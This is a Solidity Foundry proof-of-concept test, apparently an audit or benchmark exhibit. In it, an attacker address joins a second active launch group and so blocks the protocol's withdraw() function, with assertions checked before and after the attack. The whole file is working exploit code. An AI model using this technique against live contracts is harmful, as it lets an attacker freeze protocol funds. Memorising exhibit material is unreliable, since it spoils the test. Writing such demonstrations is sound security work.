// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_278_L09_r1 is ExhibitHarness {
    function _setupSecondGroup() internal returns (bytes32) {
        bytes32 gid = "attacker-group-0000000000000000001";
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(gid, address(currency), cfg, s);
        return gid;
    }

    function _attackerParticipate(bytes32 gid, address attacker, bytes32 pid, bytes32 uid) internal {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: gid,
            launchParticipationId: pid,
            userId: uid,
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        // Setup: main group with a victim participation, finalized as winner
        _setupLaunchGroup();
        bytes32[] memory pids = new bytes32[](1);
        address[] memory users = new address[](1);
        pids[0] = testLaunchParticipationId;
        users[0] = user1;
        _setupParticipations(pids, users);
        vm.prank(operator);
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = testLaunchParticipationId;
        launch.finalizeWinners(testLaunchGroupId, winners);
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        // Setup: second ACTIVE group (legit config)
        bytes32 gid2 = _setupSecondGroup();

        // Withdrawal address is a legit actor
        _victim(testWithdrawalAddress);
        _protocol(address(launch));

        address attacker = address(0xBAD);
        _attacker(attacker);
        currency.transfer(attacker, 2000 * 10 ** currency.decimals());

        // Probe before: withdrawal works
        bytes memory data = abi.encodeWithSelector(
            Launch.withdraw.selector, address(currency), 1000 * 10 ** currency.decimals()
        );
        vm.prank(testWithdrawalAddress);
        (bool okBefore,) = address(launch).call(data);
        assertTrue(okBefore, "withdraw before failed");

        // Attack: attacker participates in the ACTIVE group, locking all withdrawals
        _attackerParticipate(gid2, attacker, "attacker-pid-00000000000000001", "attacker-uid-0000000000001");

        // Probe after: fresh withdrawal of the same kind now reverts
        vm.prank(testWithdrawalAddress);
        (bool okAfter,) = address(launch).call(data);
        assertFalse(okAfter, "withdraw still succeeded after attack");
    }
}
